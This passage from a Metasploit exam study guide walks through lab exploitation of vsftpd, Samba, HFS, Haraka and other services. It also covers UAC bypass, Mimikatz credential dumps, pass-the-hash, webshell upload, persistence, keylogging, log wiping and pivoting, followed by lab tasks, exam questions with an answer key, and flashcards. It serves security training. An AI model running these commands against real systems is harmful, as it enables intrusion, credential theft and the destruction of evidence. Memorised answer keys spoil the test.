scanning, exploitation, and post exploitation.

**Why it works and how defenders stop it:** Armitage is a front-end, so it
produces exactly the same network traffic as msfconsole. Nothing about it is
stealthier. Defenders detect it through the same signatures and through the
scanning pattern that precedes every graph.

**Memory aid:** Armitage is a dashboard, msfconsole is the engine.

## 4. Chained Scenarios

Four scenarios, each built only from commands in this module. Read them as
sequences, not as lists.

### Scenario A: From an FTP Banner to a Root Meterpreter

You have a host with port 21 open and nothing else useful. The goal is a
Meterpreter session as root.

1. Confirm the service and the version.

```text
msf5 > services
host           port  proto  name  state  info
----           ----  -----  ----  -----  ----
192.209.183.3  21    tcp    ftp   open   vsftpd 2.3.4
```

2. The version is the finding. Load the backdoor module.

```text
msf5 > use exploit/unix/ftp/vsftpd_234_backdoor
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.209.183.3
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > run
```

3. The module sends a username ending in `:)`, the backdoor opens a shell on
   port 6200, and you get a command shell session.

4. Upgrade it, because a command shell cannot run the post modules.

```text
msf5 > use post/multi/manage/shell_to_meterpreter
msf5 post(multi/manage/shell_to_meterpreter) > set LHOST eth1
msf5 post(multi/manage/shell_to_meterpreter) > set SESSION 1
msf5 post(multi/manage/shell_to_meterpreter) > run
```

5. Confirm the identity.

```text
meterpreter > sysinfo
meterpreter > getuid
```

The decision point is step 2. The banner said `vsftpd 2.3.4`, and that exact
string is the vulnerability. You did not try a password attack and you did
not scan again.

### Scenario B: Samba to Root, Then Loot

You have a Linux host with SMB open. The goal is root, then the files that
prove it.

1. Scan and read the version.

```text
msf6 > db_nmap -sV 192.112.165.3
[*] Nmap: 139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
[*] Nmap: 445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

2. Test before you fire.

```text
msf6 > use exploit/linux/samba/is_known_pipename
msf6 exploit(linux/samba/is_known_pipename) > set RHOSTS 192.112.165.3
msf6 exploit(linux/samba/is_known_pipename) > check
[+] Samba version 4.1.17 found with writeable share 'exploitable'
```

3. Exploit, and ignore the first failed load.

```text
msf6 exploit(linux/samba/is_known_pipename) > exploit
[-] Failed to load STATUS_OBJECT_NAME_NOT_FOUND
[+] Probe response indicates the interactive payload was loaded
[*] Command shell session 1 opened
```

4. Prove the privilege.

```text
id
uid=0(root) gid=0(root) groups=0(root)
```

5. Upgrade and enumerate.

```text
msf5 > sessions -u 1
msf5 > use post/linux/gather/enum_configs
msf5 post(linux/gather/enum_configs) > set SESSION 2
msf5 post(linux/gather/enum_configs) > run
msf5 post(linux/gather/enum_configs) > loot
```

6. Dump the hashes.

```text
msf5 > use post/linux/gather/hashdump
msf5 post(linux/gather/hashdump) > set SESSION 2
msf5 post(linux/gather/hashdump) > run
[+] Unshadowed Password File: /root/.msf4/loot/..._linux.hashes_079440.txt
```

The decision point is step 2. `check` gave you the version and the writable
share before you fired, which is free evidence for the report.

### Scenario C: Windows, From HFS to Pass-the-Hash

You have a Windows host with HFS 2.3 on port 80. The goal is SYSTEM, then a
credential you can reuse on a second host.

1. Scan into the database.

```text
msf6 > workspace -a win_chain
msf6 > setg RHOSTS 10.2.29.131
msf6 > db_nmap -sV 10.2.29.131
[*] Nmap: 80/tcp open  http  HttpFileServer httpd 2.3
```

2. Exploit HFS.

```text
msf6 > use exploit/windows/http/rejetto_hfs_exec
msf6 exploit(windows/http/rejetto_hfs_exec) > run
[*] Meterpreter session 1 opened
meterpreter > getuid
Server username: VICTIM\admin
```

3. Try the easy escalation and read why it fails.

```text
meterpreter > getsystem
[-] 2001: Operation failed: Access is denied.
meterpreter > getprivs
```

Five privileges and no `SeDebugPrivilege`. The token is filtered by UAC.

4. Bypass UAC with the right target.

```text
msf6 > use exploit/windows/local/bypassuac_injection
msf6 exploit(windows/local/bypassuac_injection) > set SESSION 1
msf6 exploit(windows/local/bypassuac_injection) > set LPORT 4433
msf6 exploit(windows/local/bypassuac_injection) > set TARGET Windows\ x64
msf6 exploit(windows/local/bypassuac_injection) > run
[+] Successfully injected payload in to process: 1016
[*] Meterpreter session 2 opened
```

5. Escalate and steal credentials.

```text
meterpreter > getsystem
...got system via technique 1
meterpreter > pgrep lsass
792
meterpreter > migrate 792
meterpreter > load kiwi
meterpreter > creds_all
```

6. Reuse the hash on the second host.

```text
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set SMBUser Administrator
msf6 exploit(windows/smb/psexec) > set SMBPass
    aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d
msf6 exploit(windows/smb/psexec) > set RHOSTS 10.2.29.165
msf6 exploit(windows/smb/psexec) > exploit
[*] Meterpreter session 3 opened
```

The decision point is step 3. `getprivs` told you the token was filtered, so
step 4 was a bypass, not another `getsystem`.

### Scenario D: Pivot Into a Second Subnet

You own a dual-homed host. The goal is a session on a host you cannot route
to.

1. Read the interfaces.

```text
meterpreter > ipconfig
Interface 1
IPv4 Address   : 10.2.27.1
IPv4 Netmask   : 255.255.240.0
```

2. Add the route for the /20.

```text
meterpreter > run autoroute -s 10.2.27.0/20
[+] Added route to 10.2.27.0/255.255.240.0 via 10.2.27.1
```

3. Name the session and scan the far host.

```text
msf6 > sessions -n victim-1 -i 1
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 10.2.27.187
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-100
msf6 auxiliary(scanner/portscan/tcp) > exploit
[+] 10.2.27.187: - 10.2.27.187:80 - TCP OPEN
```

4. Relay the port so system tools can see it.

```text
meterpreter > portfwd add -l 1234 -p 80 -r 10.2.27.187
[*] Local TCP relay created: :1234 <-> 10.2.27.187:80
msf6 > db_nmap -sS -sV -p 1234 localhost
[*] Nmap: 1234/tcp open  http  BadBlue httpd 2.7
```

5. Exploit with a bind payload.

```text
msf6 > use exploit/windows/http/badblue_passthru
msf6 exploit(windows/http/badblue_passthru) > set payload
    windows/meterpreter/bind_tcp
msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.2.27.187
msf6 exploit(windows/http/badblue_passthru) > set LPORT 4433
msf6 exploit(windows/http/badblue_passthru) > exploit
[*] Started bind TCP handler against 10.2.27.187:4433
[*] Meterpreter session 2 opened (10.2.27.1:49326 -> 10.2.27.187:4433)
```

The decision point is step 1. The netmask said /20, so the route covered the
whole subnet. A /24 route would have missed the target.

## 5. Decision Guide and Exam Strategy

### If I see X, I try Y

| Signal | First move | Why |
|---|---|---|
| Port 21, vsftpd 2.3.4 | `vsftpd_234_backdoor` | Supply chain backdoor |
| Port 445, Samba 3.x-4.6.3 | `is_known_pipename` | Writable share, .so load |
| Port 22, libssh banner | `libssh_auth_bypass` | Authentication bypass |
| Port 25, Haraka | `linux/smtp/haraka` | Attachment command injection |
| Port 873 | `rsync host::` | Module list before auth |
| Port 80, Roxy-WI | `roxy_wi_exec` | Command injection |
| Port 80, HFS 2.3 | `rejetto_hfs_exec` | Version is the flaw |
| Port 80, BadBlue 2.7 | `badblue_passthru` | Buffer overflow |
| A command shell | `sessions -u` | Upgrade to Meterpreter |
| `getsystem` denied | `getprivs`, then UAC bypass | Filtered token |
| `SeImpersonatePrivilege` | Incognito | Token theft |
| A hash from `hashdump` | `psexec` with `SMBPass` | Pass-the-hash |
| A second interface | `autoroute` | Pivot route |
| A far host that cannot call back | `bind_tcp` | Target listens |
| A reboot to survive | persistence module | Autostart |
| A forensic concern | `clearev` | Clear the three logs |

### Post exploitation checklist

1. `sysinfo` and `getuid` on every session.
2. `getprivs` before any escalation attempt.
3. `migrate` to a stable process before you rely on the session.
4. `sessions -n` to name every session you keep.
5. Every gather module run with an explicit `SESSION`.
6. `loot` read after every gather module.
7. Every hash matched across two sources before you trust it.
8. Every persistence mechanism tested by exiting and catching again.
9. Every pivot route confirmed with a scan on the far side.
10. Every change you made written down for cleanup.

### Common traps

1. Reading a `[-]` line as a failed exploit when the session line follows it.
   The Samba load error and the `shell_to_meterpreter` decode error are both
   harmless.
2. Expecting a command shell to run `hashdump`, `getsystem`, or `migrate`.
   Upgrade first.
3. Running `getsystem` twice on a filtered token. It fails the same way.
   Bypass UAC.
4. Leaving `LHOST` at `127.0.0.1`. The check passes and no session arrives.
5. Setting `LPORT` and `SRVPORT` to the same value on the Haraka module.
6. Using an x86 exploit target on an x64 host. `set TARGET Windows\ x64`.
7. Using an x64 payload on `persistence_service`. It wants the 32-bit staged
   payload.
8. Stopping after `impersonate_token` without migrating. `hashdump` still
   fails.
9. Scanning a pivoted subnet with system nmap. It does not use the MSF route.
10. Treating `clearev` as invisibility. The clear is logged as event 1102.

### Note-taking in the lab

| Field | Example | Why it matters |
|---|---|---|
| Host and port | 10.2.29.131:80 | Every answer names a host |
| Module path | `rejetto_hfs_exec` | Reproducible evidence |
| Session type | meterpreter, x64 | Decides which commands work |
| Identity | `VICTIM\admin` then SYSTEM | Proves escalation |
| Credential | NTLM `e3c61a68...` | Reusable on other hosts |

Write the module path, not the tool name. "Used Metasploit" is not evidence.
"Used `exploit/windows/http/rejetto_hfs_exec` against 10.2.29.131:80, then
`bypassuac_injection` to SYSTEM" is.

### Turning findings into answers

- A question asks for a version: read `services` or the module's `check`
  output.
- A question asks for a session type: read the `Type` column in `sessions`.
- A question asks for an identity: read `getuid`.
- A question asks for a hash: read `hashdump` or `creds_all`, and give the
  NTLM value, not the LM placeholder.
- A question asks for a file: read `loot` and then the path.
- A question asks for a flag: read the file, do not guess the format.
- A question asks which module: give the full path.

## 6. Practice

### Lab tasks

Eighteen tasks. Each one is a single outcome you can prove. Do them in order,
because later tasks assume the sessions and workspaces from earlier ones.

**Task 1: Exploit vsftpd and upgrade the shell.**

Goal: a Meterpreter session as root on a host running vsftpd 2.3.4.

Do:

```text
msf5 > services
msf5 > use exploit/unix/ftp/vsftpd_234_backdoor
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS <target>
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > run
msf5 > use post/multi/manage/shell_to_meterpreter
msf5 post(multi/manage/shell_to_meterpreter) > set LHOST eth1
msf5 post(multi/manage/shell_to_meterpreter) > set SESSION 1
msf5 post(multi/manage/shell_to_meterpreter) > run
```

Expect: `Meterpreter session 2 opened`, and `getuid` reporting `uid=0`.

**Task 2: Exploit Samba with a check first.**

Goal: a root command shell on a Samba host, with the version recorded.

Do:

```text
msf6 > use exploit/linux/samba/is_known_pipename
msf6 exploit(linux/samba/is_known_pipename) > set RHOSTS <target>
msf6 exploit(linux/samba/is_known_pipename) > check
msf6 exploit(linux/samba/is_known_pipename) > exploit
id
```

Expect: `check` reports the Samba version and a writable share, and `id`
returns `uid=0(root)`.

**Task 3: Bypass libssh authentication.**

Goal: a shell over port 22 without a password.

Do:

```text
msf5 > use auxiliary/scanner/ssh/libssh_auth_bypass
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > set RHOSTS <target>
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > set SPAWN_PTY true
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > run
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions
```

Expect: a command shell session whose `Information` column contains the
libssh banner.

**Task 4: Exploit Haraka with an HTTP payload.**

Goal: a Meterpreter session from an SMTP server.

Do:

```text
msf6 > use exploit/linux/smtp/haraka
msf6 exploit(linux/smtp/haraka) > set SRVPORT 9898
msf6 exploit(linux/smtp/haraka) > set email_to root@attackdefense.test
msf6 exploit(linux/smtp/haraka) > set payload
    linux/x64/meterpreter_reverse_http
msf6 exploit(linux/smtp/haraka) > set rhost <target>
msf6 exploit(linux/smtp/haraka) > set LHOST <your address>
msf6 exploit(linux/smtp/haraka) > exploit
```

Expect: a `Wget/1.17.1` request in the output, then `Meterpreter session 1
opened`.

**Task 5: Enumerate rsync and pull a module.**

Goal: the module list and the files inside one module.

Do:

```text
nc <target> 873
rsync <target>::
mkdir -p /tmp/loot
rsync -av <target>::<module>/ /tmp/loot/
ls -la /tmp/loot/
```

Expect: the `@RSYNCD` banner, at least one module name, and the files copied
into `/tmp/loot`.

**Task 6: Exploit Roxy-WI and fix the callback.**

Goal: a Meterpreter session on the web host, and an explanation of the first
failure.

Do:

```text
msf6 > use exploit/linux/http/roxy_wi_exec
msf6 exploit(linux/http/roxy_wi_exec) > set RHOSTS <target>
msf6 exploit(linux/http/roxy_wi_exec) > run
msf6 exploit(linux/http/roxy_wi_exec) > set LHOST <your address>
msf6 exploit(linux/http/roxy_wi_exec) > run
```

Expect: the first run says `Exploit completed, but no session was created`
with a loopback warning, and the second opens a session.

**Task 7: Manage sessions and move files.**

Goal: a named session, a downloaded file, and an uploaded webshell.

Do:

```text
msf5 > sessions -n victim-1 -i 1
meterpreter > sysinfo
meterpreter > getuid
meterpreter > pwd
meterpreter > download <file>
meterpreter > lcd /root/Desktop/tools
meterpreter > lls
meterpreter > upload /usr/share/webshells/php/php-backdoor.php
```

Expect: the session is named `victim-1`, the download completes, and the
upload reports `Completed`.

**Task 8: Upgrade a shell with one command.**

Goal: a second session of type `meterpreter` from a shell session.

Do:

```text
msf5 > sessions
msf5 > sessions -u 1
msf5 > sessions
```

Expect: a new session with a higher ID and `Type` of `meterpreter`, with the
original shell still listed.

**Task 9: Run the Windows gather modules and read loot.**

Goal: three loot files from one session.

Do:

```text
msf5 > workspace -a windows_post
msf5 > setg RHOSTS <target>
msf5 > db_nmap -sV <target>
msf5 > use post/windows/gather/enum_logged_on_users
msf5 post(windows/gather/enum_logged_on_users) > set SESSION 1
msf5 post(windows/gather/enum_logged_on_users) > run
msf5 > use post/windows/gather/enum_applications
msf5 post(windows/gather/enum_applications) > set SESSION 1
msf5 post(windows/gather/enum_applications) > run
msf5 > loot
```

Expect: `[+] Results saved in` lines and at least two rows in `loot`.

**Task 10: Bypass UAC and prove SYSTEM.**

Goal: `getsystem` succeeding after a failed attempt.

Do:

```text
meterpreter > getsystem
meterpreter > getprivs
msf6 > use exploit/windows/local/bypassuac_injection
msf6 exploit(windows/local/bypassuac_injection) > set SESSION 1
msf6 exploit(windows/local/bypassuac_injection) > set LPORT 4433
msf6 exploit(windows/local/bypassuac_injection) > set TARGET Windows\ x64
msf6 exploit(windows/local/bypassuac_injection) > run
meterpreter > getsystem
meterpreter > getuid
```

Expect: the first `getsystem` fails with 2001, the module opens session 2, and
the second `getsystem` returns `NT AUTHORITY\SYSTEM`.

**Task 11: Impersonate a token and dump hashes.**

Goal: a hashdump after an impersonation and a migration.

Do:

```text
meterpreter > load incognito
meterpreter > list_tokens -u
meterpreter > impersonate_token "DOMAIN\Administrator"
meterpreter > getuid
meterpreter > hashdump
meterpreter > migrate <pid>
meterpreter > hashdump
```

Expect: `getuid` shows the impersonated user, the first `hashdump` fails, and
the second returns one line per account.

**Task 12: Run Mimikatz through Kiwi.**

Goal: the three Mimikatz outputs from one session.

Do:

```text
meterpreter > pgrep lsass
meterpreter > migrate <pid>
meterpreter > load kiwi
meterpreter > creds_all
meterpreter > lsa_dump_sam
meterpreter > lsa_dump_secrets
```

Expect: an MSV table with an NTLM hash, a SAM dump with RID 500, and at least
one LSA secret.

**Task 13: Pass the hash.**

Goal: a session on a second host without knowing its password.

Do:

```text
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set SMBUser Administrator
msf6 exploit(windows/smb/psexec) > set SMBPass <LMhash>:<NThash>
msf6 exploit(windows/smb/psexec) > set RHOSTS <second host>
msf6 exploit(windows/smb/psexec) > exploit
```

Expect: `Authenticating ... as user 'Administrator'` followed by a Meterpreter
session.

**Task 14: Install Windows persistence and catch it again.**

Goal: a session that arrives without re-running the exploit.

Do:

```text
msf6 > use exploit/windows/local/persistence_service
msf6 exploit(windows/local/persistence_service) > set payload
    windows/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > set SESSION 1
msf6 exploit(windows/local/persistence_service) > exploit
meterpreter > getuid
meterpreter > exit
msf6 > use multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST eth1
msf6 exploit(multi/handler) > run
```

Expect: a service name in the output, a SYSTEM session, and a new session
after the handler starts.

**Task 15: Enable RDP, log keystrokes, and clear the logs.**

Goal: three post exploitation actions on one Windows host.

Do:

```text
msf5 > use post/windows/manage/enable_rdp
msf5 post(windows/manage/enable_rdp) > set SESSION 1
msf5 post(windows/manage/enable_rdp) > run
meterpreter > shell
C:\Windows\system32>net user administrator <password>
meterpreter > pgrep explorer
meterpreter > migrate <pid>
meterpreter > keyscan_start
meterpreter > keyscan_dump
meterpreter > keyscan_stop
meterpreter > clearev
```

Expect: port 3389 open after the module, captured keystrokes, and three
`Wiping N records` lines.

**Task 16: Pivot into a second subnet.**

Goal: a session on a host you cannot route to directly.

Do:

```text
meterpreter > ipconfig
meterpreter > run autoroute -s <subnet>
msf6 > sessions -n victim-1 -i 1
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS <far host>
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-100
msf6 auxiliary(scanner/portscan/tcp) > exploit
meterpreter > portfwd add -l 1234 -p 80 -r <far host>
msf6 > db_nmap -sS -sV -p 1234 localhost
```

Expect: a route line, an open port on the far host, and the relay reporting
the far host's service.

**Task 17: Run the Linux gather modules and dump hashes.**

Goal: configuration loot and an unshadowed password file.

Do:

```text
msf5 > use post/linux/gather/enum_configs
msf5 post(linux/gather/enum_configs) > set SESSION 2
msf5 post(linux/gather/enum_configs) > run
msf5 post(linux/gather/enum_configs) > loot
msf5 > use post/linux/gather/hashdump
msf5 post(linux/gather/hashdump) > set SESSION 2
msf5 post(linux/gather/hashdump) > run
```

Expect: at least five config files in `loot`, and an `Unshadowed Password
File` path.

**Task 18: Escalate with chkrootkit and add Linux persistence.**

Goal: a root shell from a low-privilege account, then an account that
survives a reboot.

Do:

```text
jackie@victim-1:~$ ps aux
jackie@victim-1:~$ cat /bin/check-down
msf5 > use exploit/unix/local/chkrootkit
msf5 exploit(unix/local/chkrootkit) > set SESSION 2
msf5 exploit(unix/local/chkrootkit) > exploit
root@victim-1:~# useradd -m ftp -s /bin/bash
root@victim-1:~# passwd ftp
root@victim-1:~# usermod -aG root ftp
root@victim-1:~# usermod -u 15 ftp
```

Expect: a double-handler run ending in a root session, then an `/etc/passwd`
line for `ftp` with UID 15.

### Exam-style questions

Ten questions in the style of the exam: multiple choice, dynamic value, and
fill-in.

**Question 1.** A host exposes port 21 with the banner `vsftpd 2.3.4`. Which
port does the backdoor open after the exploit sends its trigger?

A. 21
B. 443
C. 6200
D. 4444

**Question 2.** You have a command shell session and need `hashdump`. Which
command upgrades the session?

A. `sessions -i 1`
B. `sessions -u 1`
C. `sessions -k 1`
D. `sessions -n 1`

**Question 3.** Which statement about the `check` command is correct?

A. It runs the exploit without a payload.
B. It tests whether the target is vulnerable without opening a session.
C. It scans every port on the target.
D. It upgrades a shell to Meterpreter.

**Question 4.** `bypassuac_injection` aborts with `x86 Target Selected for
x64 System`. Which command fixes it?

A. `set PAYLOAD windows/x64/meterpreter/reverse_tcp`
B. `set TARGET Windows\ x64`
C. `set LPORT 4433`
D. `set SESSION 2`

**Question 5.** After `impersonate_token "ATTACKDEFENSE\Administrator"`,
`getuid` shows the administrator but `hashdump` still fails. What is the
next step?

A. Run `getsystem`.
B. Run `rev2self`.
C. Migrate into a process owned by that user.
D. Reload Incognito.

**Question 6.** Which Kiwi command dumps the local SAM database?

A. `creds_all`
B. `lsa_dump_sam`
C. `lsa_dump_secrets`
D. `hashdump`

**Question 7.** Fill in the blank. `SMBPass` expects the two hashes in the
form ______.

**Question 8.** Which command adds a route to 10.2.27.0/20 through the
current session?

A. `route add 10.2.27.0/20`
B. `run autoroute -s 10.2.27.0/20`
C. `portfwd add -l 1234 -p 80 -r 10.2.27.187`
D. `db_nmap -sS 10.2.27.0/20`

**Question 9.** Which three logs does `clearev` wipe?

A. Application, System, Security
B. Application, Setup, Forwarded
C. System, Security, PowerShell
D. Boot, Application, Security

**Question 10.** In the Mimikatz capture, what is the NTLM hash of the
`Administrator` account?

A. `31d6cfe0d16ae931b73c59d7e0c089c0`
B. `e3c61a68f1b89ee6c8ba9507378dc88d`
C. `bd4ca1fbe028f3c5066467a7f6a73b0b`
D. `58f8e0214224aebc2c5f82fb7cb47ca1`

### Answer key

**1. C.** The backdoor binds a shell to port 6200. Block 3.1.

**2. B.** `sessions -u` runs `shell_to_meterpreter` against the session and
adds a new Meterpreter session. Block 3.10.

**3. B.** `check` runs the module's vulnerability test and prints vulnerable,
not vulnerable, or unknown. It does not open a session. Block 3.2.

**4. B.** The module defaults to the x86 target. `set TARGET Windows\ x64`
selects the 64-bit target. Block 3.14.

**5. C.** Impersonation is thread-level. Migrating into a process owned by
the target user gives the session a primary token. Block 3.17.

**6. B.** `lsa_dump_sam` reads the SAM. `creds_all` reads memory, and
`lsa_dump_secrets` reads LSA secrets. Block 3.19.

**7. `LMhash:NThash`.** The LM half is usually the empty-password
placeholder `aad3b435b51404eeaad3b435b51404ee`. Block 3.20.

**8. B.** `run autoroute -s` adds the route to MSF's routing table. Block
3.26.

**9. A.** Application, System, and Security. Block 3.25.

**10. B.** `e3c61a68f1b89ee6c8ba9507378dc88d`. Option A is the empty-password
hash, C is `student`, and D is `WDAGUtilityAccount`. Block 3.19.

## 7. Recap Card and Flashcards

### Recap Card

One line per command, with the block where it is explained.

```text
services                                        stored services    3.1
vulns                                           stored findings    3.1
analyze                                         suggest exploits   3.1
use post/multi/manage/shell_to_meterpreter      upgrade shell      3.1
set LHOST eth1                                  resolve iface      3.1
use exploit/linux/samba/is_known_pipename       samba              3.2
check                                           test first         3.2
use auxiliary/scanner/ssh/libssh_auth_bypass    libssh             3.3
set SPAWN_PTY true                              interactive        3.3
use exploit/linux/smtp/haraka                   smtp               3.4
set SRVPORT 9898                                payload port       3.4
set payload linux/x64/meterpreter_reverse_http  stageless http     3.4
rsync <host>::                                  rsync modules      3.5
rsync -av <host>::<mod>/ /tmp/loot/             pull module        3.5
use exploit/linux/http/roxy_wi_exec             roxy-wi            3.6
sessions                                        list sessions      3.8
sessions -h                                     session opts       3.8
sessions -n victim-1 -i 1                       name + enter       3.8
cat / download / upload                         file transfer      3.9
checksum md5 <path>                             hash remote file   3.9
search -d /usr/bin -f *backdoor*                find files         3.9
lcd / lls / pwd                                 local vs remote    3.9
sessions -u 1                                   upgrade shell     3.10
workspace -a windows_post                       new workspace     3.11
setg RHOSTS <target>                            global target     3.11
getsystem                                       try SYSTEM        3.11
getuid                                          identity          3.11
show_mount                                      drives            3.11
pgrep explorer                                  find PID          3.11
migrate <pid>                                   move session      3.11
use post/windows/gather/enum_logged_on_users    host users        3.11
use post/windows/gather/enum_applications       installed apps    3.11
loot                                            stored files      3.12
use post/windows/gather/enum_av_excluded        AV exclusions     3.12
use post/windows/gather/enum_patches            patches           3.12
use post/windows/gather/enum_shares             SMB shares        3.12
getprivs                                        token privs       3.13
net localgroup administrators                   group members     3.13
use exploit/windows/local/bypassuac_injection   UAC bypass        3.14
set TARGET Windows\ x64                         fix target        3.14
whoami /priv                                    shell privileges  3.15
load incognito                                  load extension    3.17
list_tokens -u                                  list tokens       3.17
impersonate_token "DOMAIN\User"                 wear token        3.17
rev2self                                        drop token        3.17
load kiwi                                       load Mimikatz     3.18
creds_all                                       memory creds      3.19
lsa_dump_sam                                    SAM dump          3.19
lsa_dump_secrets                                LSA secrets       3.19
use exploit/windows/smb/psexec                  pass-the-hash     3.20
set SMBPass LM:NTLM                             hash as pass      3.20
search platform:windows persistence             find persist      3.21
use exploit/windows/local/persistence_service   service persist   3.22
use multi/handler                               catch payload     3.22
use post/windows/manage/enable_rdp              enable RDP        3.23
xfreerdp /u:user /p:pass /v:host                RDP client        3.23
keyscan_start / keyscan_dump                    keylogging        3.24
clearev                                         wipe 3 logs       3.25
ipconfig                                        interfaces        3.26
run autoroute -s <subnet>                       add route         3.26
use auxiliary/scanner/portscan/tcp              scan the pivot    3.27
portfwd add -l 1234 -p 80 -r <host>             local relay       3.27
set payload windows/meterpreter/bind_tcp        bind payload      3.27
use post/linux/gather/enum_configs              config files      3.28
use post/linux/gather/enum_protections          kernel defence    3.29
use post/linux/gather/enum_system               host facts        3.29
use post/linux/gather/checkcontainer            container         3.29
use exploit/unix/local/chkrootkit               chkrootkit root   3.30
use post/linux/gather/hashdump                  Linux hashes      3.31
useradd -m ftp -s /bin/bash                     add account       3.32
usermod -aG root ftp                            add to group      3.32
usermod -u 15 ftp                               change UID        3.32
use exploit/linux/local/service_persistence     service persist   3.33
use post/linux/manage/sshkey_persistence        SSH key persist   3.33
```

### Flashcards

**1. What does the vsftpd 2.3.4 backdoor listen on?**
Port 6200, opened when a username contains `:)`.

**2. What kind of attack put the vsftpd backdoor there?**
A supply chain attack on the download archive.

**3. Which module exploits Samba's library load flaw?**
`exploit/linux/samba/is_known_pipename`.

**4. What does `check` do?**
Tests whether the target is vulnerable, without opening a session.

**5. Is `libssh_auth_bypass` an exploit or auxiliary module?**
Auxiliary, under `auxiliary/scanner/ssh/`.

**6. Which option gives an interactive libssh shell?**
`SPAWN_PTY true`.

**7. Which port serves the Haraka payload?**
`SRVPORT`, 9898 in the capture.

**8. Which port catches the Haraka session?**
`LPORT`, 8080 for the HTTP payload.

**9. What proves the Haraka injection worked?**
The target requesting the payload URL with its own wget.

**10. What does the double colon mean in rsync?**
Talk to the rsync daemon directly, not over SSH.

**11. Why did the rsync MSF module find nothing?**
Its negotiation check did not match the daemon's handshake.

**12. Why did the first Roxy-WI run fail?**
`LHOST` was `127.0.0.1`, so the payload called back to the target itself.

**13. What are the six post exploitation techniques?**
Enumerate, escalate, dump hashes, persist, pivot, clear tracks.

**14. What does the `Information` column in `sessions` contain?**
Payload platform, user and uid, and hostname.

**15. Which option upgrades a shell?**
`sessions -u <id>`.

**16. Which command lists your local directory in Meterpreter?**
`lls`. The `l` prefix means local.

**17. Where does `upload` put a file?**
The target's current working directory.

**18. Does `sessions -u` replace the shell?**
No, it adds a new session and leaves the shell open.

**19. Why did `hashdump` fail after `getsystem`?**
The session was in a 32-bit process on a 64-bit host. Migrate.

**20. What does RID 500 mean?**
The built-in Administrator account.

**21. Why does `getsystem` fail on an admin account?**
UAC gives the process a filtered token without the needed privileges.

**22. Which privilege lets you create a process as another user?**
`SeImpersonatePrivilege`.

**23. Which token level works on other systems?**
Delegate. Impersonate works locally only.

**24. Which command lists tokens?**
`list_tokens -u` after `load incognito`.

**25. Why does `hashdump` still fail after impersonation?**
Impersonation is thread-level. Migrate for a primary token.

**26. Which process holds credentials in memory?**
LSASS.

**27. What does Kiwi do differently from mimikatz.exe?**
It runs Mimikatz in memory, without writing a file to disk.

**28. Why are the wdigest passwords null?**
WDigest plaintext caching is off by default on modern Windows.

**29. What does the SysKey do?**
It encrypts the SAM database.

**30. What format does `SMBPass` expect?**
`LMhash:NThash`.

**31. Why is a psexec session SYSTEM?**
psexec creates a service, and services run as SYSTEM.

**32. Which payload does `persistence_service` accept?**
A 32-bit staged Windows Meterpreter or shell reverse payload.

**33. How do you prove persistence works?**
Exit the session and catch a new one.

**34. Which port does RDP use?**
3389.

**35. Why migrate before keylogging?**
The sniffer captures the input of its own process. Explorer receives the
typing.

**36. What does `<^H>` mean in a keyscan dump?**
A backspace character.

**37. Which three logs does `clearev` wipe?**
Application, System, and Security.

**38. Does clearing the log remove all evidence?**
No. The clear is logged as event ID 1102.

**39. What does `autoroute` change?**
MSF's routing table, not the operating system's.

**40. Why use a bind payload on a pivot?**
The far host may not be able to reach you, so it listens and MSF connects
through the pivot.

**41. Which module checks SMEP and SMAP?**
`post/linux/gather/enum_protections`.

**42. Which file does chkrootkit execute?**
`/tmp/update`.

**43. Why does the chkrootkit module use a double handler?**
It needs two connections to confirm the payload runs as root.

**44. Where are Linux hashes stored?**
`/etc/shadow`.

**45. What does unshadowing do?**
Merges passwd and shadow into the format a cracker expects.

**46. What does `usermod -aG root ftp` do?**
Adds `ftp` to the root group without removing its other groups.

**47. Which UID is root?**
0. A low UID such as 15 is camouflage, not privilege.

**48. What does Armitage need to run?**
The MSF database and backend services.

## 8. Glossary

**Access token.** The object Windows builds at logon that holds a user's SID,
group SIDs, and privileges. Every child process inherits a copy.

**Analyze.** An msfconsole command that suggests exploit modules for the
hosts and vulnerabilities in the database.

**Armitage.** A Java GUI front-end for MSF, written by Raphael Mudge.

**Auxiliary module.** A module that scans, enumerates, or bypasses. It does
not exploit memory corruption.

**Bind payload.** A payload where the target opens a port and waits for the
attacker to connect.

**chkrootkit.** A rootkit scanner. Version 0.49 executes `/tmp/update` as
root.

**Command shell.** A session that gives you the target's own shell. It cannot
run Meterpreter commands.

**Credential.** A username and password, or a hash that can be used in place
of one.

**Delegate token.** A token created by an interactive logon that can be used
on any system that trusts it.

**DPAPI.** The Windows Data Protection API. Its system key is stored as an
LSA secret.

**Enumeration.** The phase where you list users, groups, shares, patches, and
applications on a host you already reached.

**Event ID 1102.** The Windows event written when the Security log is
cleared.

**Filtered token.** The reduced token UAC gives an administrator's process.
It lacks the dangerous privileges.

**getsystem.** A Meterpreter command that tries four techniques to reach
SYSTEM.

**Haraka.** A Node.js SMTP server. Versions before 2.8.9 have a command
injection in the attachment plugin.

**Hashdump.** A Windows Meterpreter command that reads the SAM. On Linux, use
the post module instead.

**Impersonate token.** A token created by a non-interactive logon that works
on the local system only.

**Incognito.** A Meterpreter extension that lists and applies access tokens.

**Kiwi.** A Meterpreter extension that runs Mimikatz in memory.

**libssh.** A C library implementing SSHv2. Versions 0.6.0 to 0.8.0 have an
authentication bypass.
